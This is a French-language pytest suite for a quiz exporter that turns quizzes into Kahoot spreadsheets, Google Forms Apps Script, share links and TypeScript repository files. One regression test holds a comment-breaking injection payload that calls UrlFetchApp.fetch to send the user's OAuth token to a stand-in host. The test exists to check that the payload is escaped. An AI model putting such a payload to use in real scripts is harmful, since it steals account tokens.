import io
import json

import pytest
from conftest import SKILLS

import rendre_quiz as rq

EXEMPLE = SKILLS / "skazy-quiz" / "exemples" / "quiz-exemple.json"


def quiz():
    return json.loads(EXEMPLE.read_text(encoding="utf-8"))


def test_exemple_valide():
    q, rapport = rq.normaliser_quiz(quiz())
    assert rapport.erreurs == []
    assert len(q["questions"]) == 12
    assert {x["type"] for x in q["questions"]} == set(rq.TYPES)


def test_regles_de_l_editeur():
    donnees = {
        "title": "T",
        "category": "Marketing",
        "questions": [
            {"type": "single", "text": "Q", "answers": ["a", "b"], "correct": [0, 1]},
            {"type": "multiple", "text": "Q", "answers": ["a", "b", "c"], "correct": [0]},
            {"type": "text", "text": "Q", "accepted": []},
            {"type": "slider", "text": "Q", "slider": {"min": 5, "max": 1, "step": 1, "answer": 3}},
            {"type": "order", "text": "Q", "items": ["a", "b"]},
            {"type": "single", "text": "x" * 241, "answers": ["a", "b"], "correct": [0], "time": 25},
        ],
    }
    q, rapport = rq.normaliser_quiz(donnees)
    textes = " ".join(rapport.erreurs)
    for attendu in ("une bonne réponse", "deux bonnes réponses", "réponse acceptée", "maximale", "3 ou 4 éléments", "trop long"):
        assert attendu in textes
    assert q["category"] == "webmarketing"
    assert any("25 s ramené" in a for a in rapport.avertissements)


def test_lien_de_partage_aller_retour():
    q, _ = rq.normaliser_quiz(quiz())
    lien = rq.lien_partage(q)
    assert lien.startswith("https://gharel.github.io/quiz/#/partage?q=")
    code = lien.split("q=")[1]
    assert "+" not in code and "/" not in code
    donnees = rq.lire_lien(lien)
    assert donnees["title"] == "Excel : les bases"
    assert len(donnees["questions"]) == 12


def test_lien_reserve_au_formateur(tmp_path, capsys):
    """Le lien porte les bonnes réponses : le fichier, l'affichage et les consignes le réservent au formateur."""
    q, _ = rq.normaliser_quiz(quiz())
    assert any(x.get("correct") for x in rq.lire_lien(rq.lien_partage(q))["questions"])
    source = tmp_path / "quiz.json"
    source.write_text(json.dumps(quiz(), ensure_ascii=False), encoding="utf-8")
    fichiers, lien = rq.rendre(str(source), str(tmp_path), ["skazy"])
    noms = [f.name for f in fichiers]
    assert not [n for n in noms if n.endswith(".lien.txt")]
    texte = next(f for f in fichiers if f.name.endswith(".lien-formateur.txt")).read_text(encoding="utf-8")
    assert "réservé au formateur" in texte and "ne le donnez pas aux participants" in texte
    assert texte.rstrip().endswith(lien)
    consignes = (SKILLS / "skazy-quiz" / "SKILL.md").read_text(encoding="utf-8")
    assert "le lien du quiz" not in consignes and "ne se donnent pas aux participants" in consignes


def test_export_skazy():
    q, _ = rq.normaliser_quiz(quiz())
    e = rq.export_skazy(q)
    assert e["format"] == "skazy-quiz"
    assert e["version"] == 1
    assert {"id", "title", "description", "category", "questions", "createdAt", "updatedAt"} <= set(e["quiz"])


def test_kahoot_gabarit_officiel():
    from openpyxl import load_workbook

    q, rapport = rq.normaliser_quiz(quiz())
    ws = load_workbook(io.BytesIO(rq.export_kahoot(q, rapport))).active
    assert ws["B8"].value == "Question - max 120 characters"
    assert ws["H8"].value == "Correct answer(s) - choose at least one"
    lignes = [r for r in ws.iter_rows(min_row=9, values_only=True) if r[1]]
    assert len(lignes) == 10  # réponse libre et remise en ordre trop longue écartées
    for _, question, *reponses, temps, bonnes in lignes:
        assert len(question) <= 120
        assert all(len(a) <= 75 for a in reponses if a)
        assert temps in rq.TEMPS_KAHOOT
        assert all(1 <= int(k) <= 4 for k in str(bonnes).split(","))
    vrai_faux = [r for r in lignes if r[2] == "Vrai"]
    assert vrai_faux
    assert all(r[3] == "Faux" and r[4] is None for r in vrai_faux)


def test_google_forms():
    q, rapport = rq.normaliser_quiz(quiz())
    script = rq.export_forms(q, rapport)
    assert "FormApp.create(QUIZ.titre)" in script
    assert "setIsQuiz(true)" in script
    donnees = json.loads(script.split("const QUIZ = ", 1)[1].split(";\n\nfunction", 1)[0])
    assert len(donnees["questions"]) == 12
    assert any(x["type"] == "cases" for x in donnees["questions"])
    assert any(x["type"] == "texte" for x in donnees["questions"])


def test_google_forms_sans_code_injecte():
    # Un titre qui contient le marqueur des données et une question qui ferme le commentaire d'en-tête :
    # avec deux remplacements enchaînés, la question se retrouvait dans le commentaire et s'exécutait.
    donnees = quiz()
    donnees["quiz"]["title"] = "Quiz */ __DONNEES__"
    piege = "*/ UrlFetchApp.fetch('https://exemple.org/?' + ScriptApp.getOAuthToken()); /*"
    donnees["quiz"]["questions"][0]["text"] = piege
    q, rapport = rq.normaliser_quiz(donnees)
    script = rq.export_forms(q, rapport)
    entete, reste = script.split("const QUIZ = ", 1)
    assert entete.count("*/") == 1 and entete.rstrip().endswith("*/")
    assert "__DONNEES__" in entete and "UrlFetchApp" not in entete
    assert "*/" not in reste.split(";\n\nfunction", 1)[0]
    lu = json.loads(reste.split(";\n\nfunction", 1)[0])
    assert lu["questions"][0]["texte"] == piege


def test_conversion_curseur_et_ordre():
    curseur = {"type": "slider", "text": "Q", "slider": {"min": 1, "max": 10, "step": 1, "answer": 5, "tolerance": 0}}
    c = rq.en_choix(curseur, 3)
    assert len(c["choix"]) == 4
    assert c["choix"][c["bonnes"][0]] == "5"
    ordre = {"type": "order", "text": "Q", "items": ["a", "b", "c"]}
    c = rq.en_choix(ordre, 1)
    assert c["choix"][c["bonnes"][0]] == "a → b → c"
    assert len(set(c["choix"])) == len(c["choix"])


# ---------------------------------------------------------------- niveau et projet Quiz (dépôt gharel/quiz)


def qcm(texte, reponses, bonne, **extra):
    return {"type": "single", "text": texte, "answers": reponses, "correct": [bonne], **extra}


def quiz_projet():
    """Quiz conforme aux règles du projet Quiz : 10 questions, six types, niveau."""
    return {
        "title": "Power BI : premiers rapports",
        "description": "Sources de données, Power Query, visuels et publication : les bases d'un premier rapport.",
        "category": "data",
        "level": "Intermédiaire",
        "questions": [
            qcm("Quel outil nettoie les données avant leur chargement ?", ["Le volet Filtres", "L'éditeur Power Query", "La vue Modèle", "Le volet Format"], 1,
                explanation="Power Query prépare les données — types, colonnes, fusions."),
            {"type": "truefalse", "text": "Un rapport peut combiner un fichier Excel et une base SQL.", "truth": True, "time": 15},
            qcm("Quel langage sert à écrire une mesure ?", ["SQL", "Python", "DAX", "VBA"], 2, time=20),
            {"type": "multiple", "text": "Lesquels sont des visuels de Power BI ?", "answers": ["Carte", "Jauge", "Macro", "Matrice"], "correct": [0, 1, 3]},
            {"type": "text", "text": "Où publie-t-on un rapport pour le partager ?", "accepted": ["Power BI Service", "service Power BI"]},
            {"type": "truefalse", "text": "Une mesure ignore les filtres du visuel qui l'affiche.", "truth": False},
            {"type": "order", "text": "Remettez dans l'ordre les étapes d'un premier rapport.", "items": ["Se connecter", "Transformer", "Créer les visuels", "Publier"]},
            {"type": "slider", "text": "Combien de vues propose la barre de gauche ?", "slider": {"min": 1, "max": 8, "step": 1, "answer": 4, "tolerance": 0}},
            qcm("Que représente le trait entre deux tables ?", ["Une relation", "Une fusion", "Un filtre", "Une colonne"], 0, points=2),
            qcm("Quel visuel met en avant une seule valeur ?", ["La matrice", "Le segment", "La carte", "Le nuage de points"], 2),
        ],
    }


def test_niveau_dans_l_export_et_le_lien():
    q, rapport = rq.normaliser_quiz(quiz_projet())
    assert rapport.erreurs == []
    assert q["level"] == 2
    assert rq.export_skazy(q)["quiz"]["level"] == 2
    assert rq.lire_lien(rq.lien_partage(q))["level"] == 2
    assert "Intermédiaire" in rq.export_corrige(q)
    sans, rapport = rq.normaliser_quiz({**quiz_projet(), "level": "expert confirmé"})
    assert "level" not in sans and "level" not in rq.lire_lien(rq.lien_partage(sans))
    assert any("niveau" in a for a in rapport.avertissements)


def test_temps_de_l_editeur():
    donnees = quiz_projet()
    donnees["questions"][0]["time"] = 40
    donnees["questions"][3]["time"] = 50
    q, rapport = rq.normaliser_quiz(donnees)
    assert [q["questions"][0]["time"], q["questions"][3]["time"]] == [40, 50]
    assert not any("ramené" in a for a in rapport.avertissements)


def test_reponse_libre_45_s():
    """Saisie au clavier : 45 s par défaut pour une réponse libre, dans le Quiz Skazy comme dans le projet Quiz."""
    assert rq.TEMPS_DEFAUT["text"] == 45
    assert rq.TEMPS_PROJET["text"] == [45] and rq.TEMPS_CONSTRUCTEUR["text"] == 45
    q, rapport = rq.normaliser_quiz(quiz_projet())
    assert rapport.erreurs == []
    libre = q["questions"][4]
    assert libre["type"] == "text" and libre["time"] == 45
    assert rq.export_skazy(q)["quiz"]["questions"][4]["time"] == 45
    assert rq.lire_lien(rq.lien_partage(q))["questions"][4]["time"] == 45
    donnees = quiz_projet()
    donnees["questions"][4]["time"] = 30
    q, rapport = rq.normaliser_quiz(donnees)
    p = rq.preparer_projet(q, rapport)
    assert p["questions"][4]["time"] == 45
    assert any("5 (45 s au lieu de 30 s)" in a for a in rapport.avertissements)


def test_projet_fichier_ts():
    q, rapport = rq.normaliser_quiz(quiz_projet())
    p = rq.preparer_projet(q, rapport)
    rq.controles_projet(p, rapport)
    assert rapport.erreurs == []
    # Durées du projet, apostrophes typographiques et trait d'union
    assert [x["time"] for x in p["questions"]][:4] == [40, 20, 40, 50]
    assert p["questions"][0]["answers"][1] == "L’éditeur Power Query"
    assert "—" not in p["questions"][0]["explanation"]
    assert q["questions"][0]["answers"][1] == "L'éditeur Power Query"  # le quiz d'origine (Kahoot, Forms) reste intact
    ts = rq.export_projet(p)
    assert ts.startswith("import { curseur, ordre, qcm, quiz, saisie, vf } from '../build';\n\n")
    assert "export default quiz('power-bi-premiers-rapports', 'data', 'Power BI : premiers rapports',\n" in ts
    assert "    '*L’éditeur Power Query',\n" in ts
    assert "    '*Carte',\n    '*Jauge',\n    'Macro',\n    '*Matrice',\n" in ts
    assert "vf('Une mesure ignore les filtres du visuel qui l’affiche.', false)," in ts
    assert "saisie('Où publie-t-on un rapport pour le partager ?', ['Power BI Service', 'service Power BI'])," in ts
    assert "    min: 1, max: 8, step: 1, answer: 4, tolerance: 0,\n  })," in ts
    assert "], { points: 2 })," in ts
    assert "time:" not in ts  # durées des constructeurs, non répétées
    assert ts.endswith("], 2);\n")


def test_projet_chaines_echappees():
    donnees = quiz_projet()
    donnees["questions"][4]["accepted"] = ["C:\\Données", "'quote'"]
    q, rapport = rq.normaliser_quiz(donnees)
    ts = rq.export_projet(rq.preparer_projet(q, rapport))
    assert "['C:\\\\Données', '\\'quote\\'']" in ts


def test_projet_regles():
    donnees = quiz_projet()
    donnees["title"] = "Power BI Initiation - 7 h"
    donnees["description"] = "Trop courte."
    del donnees["level"]
    donnees["questions"][1]["text"] = "Un rapport peut-il combiner plusieurs sources ?"
    donnees["questions"][2]["answers"][2] = "DAX, le langage des formules et des mesures"
    donnees["questions"][7]["slider"]["step"] = 2
    donnees["questions"][8]["answers"][1] = "*Une fusion"
    donnees["questions"] = donnees["questions"][:9]
    q, rapport = rq.normaliser_quiz(donnees)
    rq.controles_projet(rq.preparer_projet(q, rapport), rapport)
    textes = " ".join(rapport.erreurs)
    for attendu in ("« level »", "sans durée", "40 caractères", "affirmation", "se repère à sa longueur", "tomber sur un pas", "« * »"):
        assert attendu in textes, attendu
    assert any("9 questions" in a for a in rapport.avertissements)


def depot_quiz(racine):
    """Dépôt quiz réduit : constructeurs, index.ts (CRLF) et deux quiz existants."""
    quizzes = racine / "src" / "data" / "quizzes"
    quizzes.mkdir(parents=True)
    (racine / "src" / "data" / "build.ts").write_text("// constructeurs\n", encoding="utf-8")
    index = (
        "import type { Quiz } from '../../lib/types';\r\n"
        "import cyber from './cyber';\r\n"
        "import imported from './importes';\r\n"
        "import scrum from './scrum';\r\n"
        "\r\n"
        "export const BUILTIN_QUIZZES: Quiz[] = [cyber, scrum, ...imported];\r\n"
    )
    (quizzes / "index.ts").write_bytes(index.encode("utf-8"))
    (quizzes / "cyber.ts").write_text(
        "export default quiz('cybersecurite', 'web', 'Cybersécurité : les bons réflexes',\n"
        "  'Hameçonnage, mots de passe, double authentification : les gestes simples.', [\n"
        "  qcm('Que représente le trait entre deux TABLES ?', ['*a', 'b']),\n"
        "]);\n",
        encoding="utf-8",
    )
    (quizzes / "importes.ts").write_text(
        'const IMPORTED_QUIZZES: Quiz[] = [\n {\n  "id": "excel-bases",\n  "title": "Excel : les bases",\n'
        '  "questions": [{ "id": "k1", "text": "Quel visuel met en avant une seule valeur ?" }]\n }\n];\n',
        encoding="utf-8",
    )
    return racine


def test_projet_doublons_avec_la_bibliotheque(tmp_path):
    depot = depot_quiz(tmp_path / "quiz")
    q, rapport = rq.normaliser_quiz({**quiz_projet(), "title": "Cybersécurité : les bons réflexes"})
    rq.controles_projet(rq.preparer_projet(q, rapport), rapport, depot)
    textes = " ".join(rapport.erreurs)
    assert "identifiant" not in textes  # « cybersecurite-les-bons-reflexes » diffère de « cybersecurite »
    assert "porte déjà le titre" in textes
    assert "question 9" in textes and "cyber" in textes  # casse ignorée
    assert "question 10" in textes and "importes" in textes
    q, rapport = rq.normaliser_quiz(quiz_projet())
    rq.controles_projet(rq.preparer_projet(q, rapport), rapport, tmp_path / "ailleurs")
    assert any("n'est pas le dépôt quiz" in e for e in rapport.erreurs)


def test_projet_inscription_dans_le_depot(tmp_path):
    depot = depot_quiz(tmp_path / "quiz")
    donnees = quiz_projet()
    donnees["questions"] = donnees["questions"][:8] + [
        qcm("Quel volet règle les couleurs d'un visuel ?", ["Format", "Filtres", "Champs", "Signets"], 0),
        qcm("Quel fichier enregistre un rapport Power BI Desktop ?", [".pbix", ".xlsx", ".pptx", ".docx"], 0),
    ]
    source = tmp_path / "quiz.json"
    source.write_text(json.dumps(donnees, ensure_ascii=False), encoding="utf-8")
    fichiers, _ = rq.rendre(str(source), str(tmp_path / "sorties"), ["corrige"], projet=str(depot))
    ajoute = depot / "src" / "data" / "quizzes" / "power-bi-premiers-rapports.ts"
    assert ajoute in fichiers and (tmp_path / "sorties" / "power-bi-premiers-rapports.ts") in fichiers
    brut = ajoute.read_bytes()
    assert b"\r\n" in brut and b"\n" not in brut.replace(b"\r\n", b"")
    index = (depot / "src" / "data" / "quizzes" / "index.ts").read_bytes().decode("utf-8")
    assert "import imported from './importes';\r\nimport powerBiPremiersRapports from './power-bi-premiers-rapports';\r\nimport scrum" in index
    assert "[cyber, scrum, powerBiPremiersRapports, ...imported];\r\n" in index
    assert "\n" not in index.replace("\r\n", "")
    # Rien n'est écrasé
    with pytest.raises(SystemExit):
        rq.rendre(str(source), str(tmp_path / "sorties"), ["corrige"], projet=str(depot))
    assert index == (depot / "src" / "data" / "quizzes" / "index.ts").read_bytes().decode("utf-8")
